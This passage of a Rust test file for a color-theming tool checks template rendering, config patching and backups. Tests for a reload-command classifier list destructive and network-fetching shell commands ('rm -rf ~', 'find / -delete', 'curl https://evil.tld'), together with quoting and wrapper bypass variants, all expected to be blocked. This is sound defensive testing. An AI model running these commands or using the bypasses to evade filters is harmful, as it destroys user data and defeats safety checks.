    let original_ini = "[Settings]\ngtk-font-name=Inter 11\ngtk-theme-name=Breeze\n";
    let settings_ini = gtk_dir.join("settings.ini");
    fs::write(&settings_ini, original_ini).unwrap();

    let colors_css = gtk_dir.join("colors-termonet.css");
    let rule_toml = format!(
        r#"
version = 2
name = "GTK 3"
template = "gtk-3.tmpl"
output_path = "{}"
target_config = "{}"
import_line = "@import 'colors-termonet.css';"
import_position = "top"

[[patches]]
format = "ini"
path = "{}"
section = "Settings"

[patches.set]
gtk-theme-name = "{{% if is_dark %}}adw-gtk3-dark{{% else %}}adw-gtk3{{% endif %}}"
gtk-application-prefer-dark-theme = "{{% if is_dark %}}true{{% else %}}false{{% endif %}}"
"#,
        colors_css.display(),
        gtk_css.display(),
        settings_ini.display(),
    );
    let rule = ProgramRule::from_toml(&rule_toml).unwrap();
    let engine = TemplateEngine::new();
    let palette = test_palette(0x33, 0x66, 0x99);

    // Apply in dark mode with backups enabled
    apply_from_templates_dir(&rule, &engine, &palette, true, true, Some(&tpl_dir)).unwrap();

    let rendered_css = fs::read_to_string(&colors_css).unwrap();
    assert!(rendered_css.contains("@define-color surface #"));

    let updated_gtk_css = fs::read_to_string(&gtk_css).unwrap();
    assert!(updated_gtk_css.contains("@import 'colors-termonet.css';"));
    assert!(updated_gtk_css.contains("font-family: Inter;"));
    assert_eq!(
        fs::read_to_string(gtk_dir.join("gtk.css.original")).unwrap(),
        original_css
    );

    let dark_ini = fs::read_to_string(&settings_ini).unwrap();
    assert!(
        dark_ini.contains("gtk-theme-name=adw-gtk3-dark"),
        "dark_ini:\n{dark_ini}"
    );
    assert!(
        dark_ini.contains("gtk-application-prefer-dark-theme=true"),
        "dark_ini:\n{dark_ini}"
    );
    assert!(dark_ini.contains("gtk-font-name=Inter 11"));
    assert_eq!(
        fs::read_to_string(gtk_dir.join("settings.ini.original")).unwrap(),
        original_ini
    );

    // Toggle to light mode and verify updated INI + immutable .original backup
    apply_from_templates_dir(&rule, &engine, &palette, false, true, Some(&tpl_dir)).unwrap();

    let light_ini = fs::read_to_string(&settings_ini).unwrap();
    assert!(light_ini.contains("gtk-theme-name=adw-gtk3\n"));
    assert!(light_ini.contains("gtk-application-prefer-dark-theme=false"));
    assert!(light_ini.contains("gtk-font-name=Inter 11"));
    assert_eq!(
        fs::read_to_string(gtk_dir.join("settings.ini.original")).unwrap(),
        original_ini
    );

    let _ = fs::remove_dir_all(&temp_dir);
}

#[test]
fn test_apply_vscodium_create_if_missing_and_jsonc_patch() {
    let temp_dir = std::env::temp_dir().join(format!(
        "termonet_test_vscodium_apply_{}",
        std::process::id()
    ));
    let _ = fs::remove_dir_all(&temp_dir);
    let tpl_dir = temp_dir.join("templates");
    let ext_dir = temp_dir.join("ext");
    let user_dir = temp_dir.join("User");
    fs::create_dir_all(&tpl_dir).unwrap();
    fs::create_dir_all(&user_dir).unwrap();

    fs::write(
        tpl_dir.join("vscodium-theme.tmpl"),
        "{ \"mode\": \"{% if is_dark %}dark{% else %}light{% endif %}\", \"bg\": \"{{ theme.surface.hex }}\" }\n",
    )
    .unwrap();
    fs::write(
        tpl_dir.join("vscodium-package.tmpl"),
        "{ \"name\": \"termonet-theme\", \"version\": \"1.0.0\" }\n",
    )
    .unwrap();

    let settings_json = user_dir.join("settings.json");
    fs::write(
        &settings_json,
        "{\n  // Keep user comment\n  \"editor.fontSize\": 14,\n  \"workbench.colorTheme\": \"Default Dark+\"\n}\n",
    )
    .unwrap();

    let theme_path = ext_dir.join("themes/termonet-color-theme.json");
    let package_path = ext_dir.join("package.json");
    let rule_toml = format!(
        r#"
version = 2
name = "VSCodium"
template = "vscodium-theme.tmpl"
output_path = "{}"

[[files]]
template = "vscodium-package.tmpl"
output_path = "{}"
write_mode = "create_if_missing"

[[patches]]
format = "json"
path = "{}"

[patches.set]
"workbench.colorTheme" = "{{% if is_dark %}}Termonet Dark{{% else %}}Termonet Light{{% endif %}}"
"#,
        theme_path.display(),
        package_path.display(),
        settings_json.display(),
    );

    let rule = ProgramRule::from_toml(&rule_toml).unwrap();
    let engine = TemplateEngine::new();
    let palette = test_palette(0x22, 0x44, 0x88);

    // Initial dark apply creates theme, package.json, and patches settings.json
    apply_from_templates_dir(&rule, &engine, &palette, true, true, Some(&tpl_dir)).unwrap();

    assert!(
        fs::read_to_string(&theme_path)
            .unwrap()
            .contains("\"mode\": \"dark\"")
    );
    assert!(
        fs::read_to_string(&package_path)
            .unwrap()
            .contains("\"name\": \"termonet-theme\"")
    );
    let settings_after_dark = fs::read_to_string(&settings_json).unwrap();
    assert!(settings_after_dark.contains("// Keep user comment"));
    assert!(settings_after_dark.contains("\"editor.fontSize\": 14"));
    assert!(settings_after_dark.contains("\"workbench.colorTheme\": \"Termonet Dark\""));

    // Modify package.json on disk, then re-apply in light mode
    let custom_pkg = "{ \"name\": \"user-customized\" }\n";
    fs::write(&package_path, custom_pkg).unwrap();

    apply_from_templates_dir(&rule, &engine, &palette, false, true, Some(&tpl_dir)).unwrap();

    assert_eq!(fs::read_to_string(&package_path).unwrap(), custom_pkg);
    assert!(
        fs::read_to_string(&theme_path)
            .unwrap()
            .contains("\"mode\": \"light\"")
    );
    let settings_after_light = fs::read_to_string(&settings_json).unwrap();
    assert!(settings_after_light.contains("// Keep user comment"));
    assert!(settings_after_light.contains("\"workbench.colorTheme\": \"Termonet Light\""));

    // CreateIfMissing must fail when destination is an existing directory
    let dir_dest = temp_dir.join("existing_dir");
    fs::create_dir_all(&dir_dest).unwrap();
    let dir_rule = ProgramRule::from_toml(&format!(
        r#"
version = 2
name = "DirDest"

[[files]]
content = "hello"
output_path = "{}"
write_mode = "create_if_missing"
"#,
        dir_dest.display()
    ))
    .unwrap();
    let dir_err =
        apply_from_templates_dir(&dir_rule, &engine, &palette, true, false, Some(&tpl_dir));
    assert!(matches!(
        dir_err,
        Err(crate::error::TermonetError::Config(_))
    ));

    let _ = fs::remove_dir_all(&temp_dir);
}

#[test]
fn test_apply_file_create_if_missing_preserves_existing_while_updating_target_config() {
    let temp_dir = std::env::temp_dir().join(format!(
        "termonet_test_file_cim_import_{}",
        std::process::id()
    ));
    let _ = fs::remove_dir_all(&temp_dir);
    fs::create_dir_all(&temp_dir).unwrap();

    let extra_out = temp_dir.join("colors-init.conf");
    let target_cfg = temp_dir.join("main.conf");
    let existing_extra = "# user customized file\ncolor = #123456\n";
    let original_main = "# main config\nfont_size = 12\n";
    fs::write(&extra_out, existing_extra).unwrap();
    fs::write(&target_cfg, original_main).unwrap();

    let rule = ProgramRule::from_toml(&format!(
        r#"
version = 2
name = "CreateIfMissingWithImport"

[[files]]
content = "color = {{{{ theme.primary.hex }}}}\n"
output_path = "{}"
write_mode = "create_if_missing"
target_config = "{}"
import_line = "include colors-init.conf"
import_position = "top"
"#,
        extra_out.display(),
        target_cfg.display(),
    ))
    .unwrap();

    let engine = TemplateEngine::new();
    let palette = test_palette(0x11, 0x22, 0x33);
    apply_from_templates_dir(&rule, &engine, &palette, true, true, None).unwrap();

    // Existing output_path must remain untouched because write_mode = "create_if_missing"
    assert_eq!(fs::read_to_string(&extra_out).unwrap(), existing_extra);

    // target_config must still receive the injected import_line and master backup
    let updated_main = fs::read_to_string(&target_cfg).unwrap();
    assert!(updated_main.starts_with(
        "# >>> termonet colors >>>\ninclude colors-init.conf\n# <<< termonet colors <<<\n"
    ));
    assert!(updated_main.contains("font_size = 12"));
    assert_eq!(
        fs::read_to_string(temp_dir.join("main.conf.original")).unwrap(),
        original_main
    );

    let _ = fs::remove_dir_all(&temp_dir);
}

#[test]
fn test_apply_preflight_path_safety_aborts_before_any_writes() {
    let temp_dir =
        std::env::temp_dir().join(format!("termonet_test_preflight_{}", std::process::id()));
    let _ = fs::remove_dir_all(&temp_dir);
    let tpl_dir = temp_dir.join("templates");
    fs::create_dir_all(&tpl_dir).unwrap();
    fs::write(tpl_dir.join("a.tmpl"), "color={{ theme.primary.hex }}\n").unwrap();

    let valid_output = temp_dir.join(".config/app/a.conf");
    let forbidden_target = if AppPaths::home_dir().is_some() {
        "~/.ssh/config"
    } else {
        "/etc/termonet_forbidden_test.conf"
    };

    // Case 1: forbidden [[files]][0] aborts before primary output_path is written
    let bad_file_rule = ProgramRule::from_toml(&format!(
        r#"
version = 2
name = "BadFileRule"
template = "a.tmpl"
output_path = "{}"

[[files]]
content = "Host *\n"
output_path = "{}"
"#,
        valid_output.display(),
        forbidden_target,
    ))
    .unwrap();

    let engine = TemplateEngine::new();
    let palette = test_palette(0x55, 0x22, 0x77);

    let res_file = apply_from_templates_dir(
        &bad_file_rule,
        &engine,
        &palette,
        true,
        false,
        Some(&tpl_dir),
    );
    assert!(res_file.is_err(), "Forbidden [[files]][0] path must fail");
    assert!(
        !valid_output.exists(),
        "Pre-flight safety check must abort before writing primary output_path"
    );

    // Case 2: forbidden [[patches]][0] aborts before primary output_path is written
    let bad_patch_rule = ProgramRule::from_toml(&format!(
        r#"
version = 2
name = "BadPatchRule"
template = "a.tmpl"
output_path = "{}"

[[patches]]
format = "ini"
path = "{}"
set = {{ key = "val" }}
"#,
        valid_output.display(),
        forbidden_target,
    ))
    .unwrap();

    let res_patch = apply_from_templates_dir(
        &bad_patch_rule,
        &engine,
        &palette,
        true,
        false,
        Some(&tpl_dir),
    );
    assert!(
        res_patch.is_err(),
        "Forbidden [[patches]][0] path must fail"
    );
    assert!(
        !valid_output.exists(),
        "Pre-flight safety check must abort before writing primary output_path"
    );

    let _ = fs::remove_dir_all(&temp_dir);
}

#[test]
fn test_apply_theme_condition_and_pure_patch_rule() {
    let temp_dir = std::env::temp_dir().join(format!(
        "termonet_test_when_pure_patch_{}",
        std::process::id()
    ));
    let _ = fs::remove_dir_all(&temp_dir);
    fs::create_dir_all(&temp_dir).unwrap();

    let dark_file = temp_dir.join("dark.txt");
    let light_file = temp_dir.join("light.txt");
    let app_conf = temp_dir.join("app.conf");
    fs::write(&app_conf, "base = 1\n").unwrap();

    let conditional_rule = ProgramRule::from_toml(&format!(
        r#"
version = 2
name = "ConditionalRule"

[[files]]
content = "dark-only\n"
output_path = "{}"
when = "dark"

[[files]]
content = "light-only\n"
output_path = "{}"
when = "light"

[[patches]]
format = "marker_block"
path = "{}"
content = "mode = dark"
marker_id = "dark-sec"
when = "dark"

[[patches]]
format = "marker_block"
path = "{}"
content = "mode = light"
marker_id = "light-sec"
when = "light"
"#,
        dark_file.display(),
        light_file.display(),
        app_conf.display(),
        app_conf.display(),
    ))
    .unwrap();

    let engine = TemplateEngine::new();
    let palette = test_palette(0x10, 0x80, 0x40);

    // Apply in dark mode: only dark file and dark patch execute
    apply_from_templates_dir(&conditional_rule, &engine, &palette, true, false, None).unwrap();

    assert_eq!(fs::read_to_string(&dark_file).unwrap(), "dark-only");
    assert!(!light_file.exists());
    let conf_dark = fs::read_to_string(&app_conf).unwrap();
    assert!(conf_dark.contains("dark-sec"));
    assert!(conf_dark.contains("mode = dark"));
    assert!(!conf_dark.contains("light-sec"));

    // Pure [[patches]] rule without top-level template/output_path or [[files]]
    let ini_path = temp_dir.join("pure.ini");
    fs::write(&ini_path, "[Theme]\nvariant=old\n").unwrap();
    let pure_patch_rule = ProgramRule::from_toml(&format!(
        r#"
version = 2
name = "PurePatch"

[[patches]]
format = "ini"
path = "{}"
section = "Theme"
when = "light"

[patches.set]
variant = "termonet-light"
"#,
        ini_path.display(),
    ))
    .unwrap();

    // Skipped in dark mode
    apply_from_templates_dir(&pure_patch_rule, &engine, &palette, true, false, None).unwrap();
    assert_eq!(
        fs::read_to_string(&ini_path).unwrap(),
        "[Theme]\nvariant=old\n"
    );

    // Applied cleanly in light mode
    apply_from_templates_dir(&pure_patch_rule, &engine, &palette, false, false, None).unwrap();
    assert_eq!(
        fs::read_to_string(&ini_path).unwrap(),
        "[Theme]\nvariant=termonet-light\n"
    );

    let _ = fs::remove_dir_all(&temp_dir);
}

#[test]
fn test_classify_reload_cmd_blocks_shell_bypasses_and_tightens_green() {
    for red in [
        "(curl https://evil.tld)",
        "{ rm -rf ~; }",
        "! rm -rf ~",
        r"\rm -rf ~",
        r"r\m -rf ~",
        "c'u'rl https://evil.tld",
        "r\"\"m -rf ~",
        "env -i rm -rf ~",
        "env -u PATH rm -rf ~",
        "env -S 'rm -rf ~'",
        "X=rm; $X -rf ~",
        "echo x | tee ~/.bashrc",
        "sh < /tmp/evil.sh",
        "find / -delete",
        "echo a | xargs rm",
        "busybox rm -rf ~",
    ] {
        assert_eq!(
            classify_reload_cmd(red),
            HookTrustLevel::Red,
            "Expected Red for bypass '{red}'"
        );
    }

    for yellow in [
        "kitten @ launch /bin/evil",
        "pkill -USR1 -u root kitty",
        "pkill -USR1 kitty extra",
    ] {
        assert_eq!(
            classify_reload_cmd(yellow),
            HookTrustLevel::Yellow,
            "Expected Yellow (not Green) for '{yellow}'"
        );
    }

    for green in [
        "pkill -USR1 kitty",
        "kitten @ set-colors -a /tmp/c.conf",
        "kitten @ load-config",
    ] {
        assert_eq!(
            classify_reload_cmd(green),
            HookTrustLevel::Green,
            "Expected Green for '{green}'"
        );
    }
}

#[test]
fn test_target_path_policy_blocks_additional_shell_and_env_dirs() {
    if let Some(home) = AppPaths::home_dir() {
        for forbidden in [
            home.join(".bash_logout"),
            home.join(".config/fish/conf.d/evil.fish"),
            home.join(".config/environment.d/evil.conf"),
        ] {
            assert!(
                check_target_path_safety(&forbidden).is_err(),
                "Protected path must be rejected: {}",
                forbidden.display()
            );
        }
    }
}

#[test]
fn test_in_memory_patch_batching_for_nine_ini_patches_preserves_single_backup() {
    let temp_dir =
        std::env::temp_dir().join(format!("termonet_test_batch_9_ini_{}", std::process::id()));
    let _ = fs::remove_dir_all(&temp_dir);
    fs::create_dir_all(&temp_dir).unwrap();

    let kdeglobals = temp_dir.join("kdeglobals");
    let initial_content = "[General]\nName=Breeze\n";
    fs::write(&kdeglobals, initial_content).unwrap();

    let mut rule_toml = String::from("version = 2\nname = \"KDE Colors\"\n");
    for idx in 1..=9 {
        rule_toml.push_str(&format!(
            "\n[[patches]]\nformat = \"ini\"\npath = \"{}\"\nsection = \"Section{idx}\"\n\n[patches.set]\nBackgroundNormal = \"{{{{ dark.surface.r }}}},{idx},0\"\n",
            kdeglobals.display()
        ));
    }
    let rule = ProgramRule::from_toml(&rule_toml).unwrap();

    let engine = TemplateEngine::new();
    let palette = test_palette(0x40, 0x70, 0xb0);

    apply_from_templates_dir(&rule, &engine, &palette, true, true, None).unwrap();

    let after_first = fs::read_to_string(&kdeglobals).unwrap();
    for idx in 1..=9 {
        assert!(
            after_first.contains(&format!("[Section{idx}]")),
            "Missing patched section Section{idx}"
        );
    }

    let original_backup = temp_dir.join("kdeglobals.original");
    let rolling_backup = temp_dir.join("kdeglobals.bak");
    assert_eq!(
        fs::read_to_string(&original_backup).unwrap(),
        initial_content
    );
    assert_eq!(
        fs::read_to_string(&rolling_backup).unwrap(),
        initial_content,
        ".bak must capture pre-apply state once across all 9 batched patches"
    );

    // Second apply with identical palette must be a complete no-op
    let mtime_before = fs::metadata(&kdeglobals).unwrap().modified().unwrap();
    std::thread::sleep(std::time::Duration::from_millis(20));
    apply_from_templates_dir(&rule, &engine, &palette, true, true, None).unwrap();
    let mtime_after = fs::metadata(&kdeglobals).unwrap().modified().unwrap();
    assert_eq!(mtime_before, mtime_after);
    assert_eq!(
        fs::read_to_string(&rolling_backup).unwrap(),
        initial_content
    );

    let _ = fs::remove_dir_all(&temp_dir);
}

#[test]
fn test_program_rule_validate_top_level_target_config_and_import_line() {
    let empty_import = ProgramRule::from_toml(
        r#"
version = 1
name = "EmptyImport"
template = "a.tmpl"
output_path = "~/.config/a/colors.conf"
target_config = "~/.config/a/app.conf"
import_line = "   "
"#,
    );
    assert!(matches!(empty_import, Err(TermonetError::Config(_))));

    let import_without_target = ProgramRule::from_toml(
        r#"
version = 1
name = "OrphanImport"
template = "a.tmpl"
output_path = "~/.config/a/colors.conf"
import_line = "include colors.conf"
"#,
    );
    assert!(matches!(
        import_without_target,
        Err(TermonetError::Config(_))
    ));
}

#[test]
fn test_extra_display_targets_groups_duplicate_patch_targets() {
    let mut rule_toml = String::from(
        "version = 2\nname = \"KDE Colors\"\ntemplate = \"kde.tmpl\"\noutput_path = \"~/.local/share/color-schemes/Termonet.colors\"\n",
    );
    for idx in 1..=9 {
        rule_toml.push_str(&format!(
            "\n[[patches]]\nformat = \"ini\"\npath = \"~/.config/kdeglobals\"\nsection = \"S{idx}\"\n[patches.set]\nKey = \"Val\"\n"
        ));
    }
    let rule = ProgramRule::from_toml(&rule_toml).unwrap();
    assert_eq!(
        rule.extra_display_targets(),
        vec!["~/.config/kdeglobals [patch:ini x9]".to_string()]
    );
}

#[test]
fn test_classify_reload_cmd_unwraps_linux_command_wrappers() {
    for red in [
        "nice rm -rf ~",
        "nice -n 10 rm -rf ~",
        "nice -n10 curl https://evil.tld",
        "nice --adjustment=5 sh -c 'echo x'",
        "/usr/bin/nice -10 rm -rf ~",
        "nice -- curl https://evil.tld",
        "ionice -c 3 rm -rf ~",
        "ionice -c3 -n7 curl https://evil.tld",
        "ionice --class 2 --classdata 4 sh -c 'id'",
        "ionice -- rm -rf ~",
        "timeout 5 rm -rf ~",
        "timeout -s KILL 5s curl https://evil.tld",
        "timeout -k 2 --signal=TERM 10 sh -c 'id'",
        "timeout -- 5 rm -rf ~",
        "setsid rm -rf ~",
        "setsid -f -w curl https://evil.tld",
        "/usr/bin/setsid -- sh -c 'id'",
        "stdbuf -o0 rm -rf ~",
        "stdbuf -i 0 -o L -e 0 curl https://evil.tld",
        "stdbuf --output=0 -- sh -c 'id'",
        "chrt -r 10 rm -rf ~",
        "chrt --fifo 5 curl https://evil.tld",
        "chrt -T 1000 -P 2000 -D 1500 0 rm -rf ~",
        "chrt -p 1234 rm -rf ~",
        "nice -n 10 setsid -f timeout -k 2 5s ionice -c3 stdbuf -o0 chrt -r 1 curl https://evil.tld",
        "env -uFOO rm -rf ~",
        "env -C/tmp curl https://evil.tld",
        "env -uPATH -C/tmp sh -c 'id'",
    ] {
        assert_eq!(
            classify_reload_cmd(red),
            HookTrustLevel::Red,
            "Expected Red for wrapped command '{red}'"
        );
    }

    for yellow in [
        "nice -n 10 pkill -USR1 kitty",
        "timeout 5 hyprctl reload",
        "setsid -f waybar",
        "ionice -c 3 swaymsg reload",
        "stdbuf -o0 makoctl reload",
        "chrt -o 0 dunstctl reload",
        "env -uFOO pkill -USR1 kitty",
        "env -C/tmp hyprctl reload",
    ] {
        assert_eq!(
            classify_reload_cmd(yellow),
            HookTrustLevel::Yellow,
            "Expected Yellow for benign wrapped command '{yellow}'"
        );
    }
}

#[test]
fn test_template_rule_and_safety_errors_localize_in_ru_and_en() {
    let empty_name_toml = r#"
version = 1
name = "   "
template = "a.tmpl"
output_path = "~/.config/a/colors.conf"
"#;

    crate::i18n::with_language(crate::config::Language::Ru, || {
        let name_err =
            ProgramRule::from_toml(empty_name_toml).expect_err("Expected empty rule name error");
        assert!(
            name_err.to_string().contains("не может быть пустым"),
            "Expected Russian empty name error, got: {name_err}"
        );

        let marker_err = inject_import_cow(
            "# >>> termonet colors >>>\ninclude old.conf\n",
            "include new.conf",
            ImportPosition::Bottom,
            CommentStyle::Hash,
        )
        .expect_err("Expected unclosed marker error");
        assert!(
            marker_err.to_string().contains("без закрывающего маркера"),
            "Expected Russian unclosed marker error, got: {marker_err}"
        );

        let json_err = patch_json::patch_jsonc_content("[1, 2, 3]", &serde_json::Map::new())
            .expect_err("Expected non-object JSON root error");
        assert!(
            json_err.to_string().contains("должен быть объектом"),
            "Expected Russian JSON root error, got: {json_err}"
        );
    });

    crate::i18n::with_language(crate::config::Language::En, || {
        let name_err =
            ProgramRule::from_toml(empty_name_toml).expect_err("Expected empty rule name error");
        assert!(
            name_err.to_string().contains("must not be empty"),
            "Expected English empty name error, got: {name_err}"
        );

        let marker_err = inject_import_cow(
            "# >>> termonet colors >>>\ninclude old.conf\n",
            "include new.conf",
            ImportPosition::Bottom,
            CommentStyle::Hash,
        )
        .expect_err("Expected unclosed marker error");
        assert!(
            marker_err
                .to_string()
                .contains("without matching closing marker"),
            "Expected English unclosed marker error, got: {marker_err}"
        );

        let json_err = patch_json::patch_jsonc_content("[1, 2, 3]", &serde_json::Map::new())
            .expect_err("Expected non-object JSON root error");
        assert!(
            json_err.to_string().contains("must be a JSON object"),
            "Expected English JSON root error, got: {json_err}"
        );
    });
}
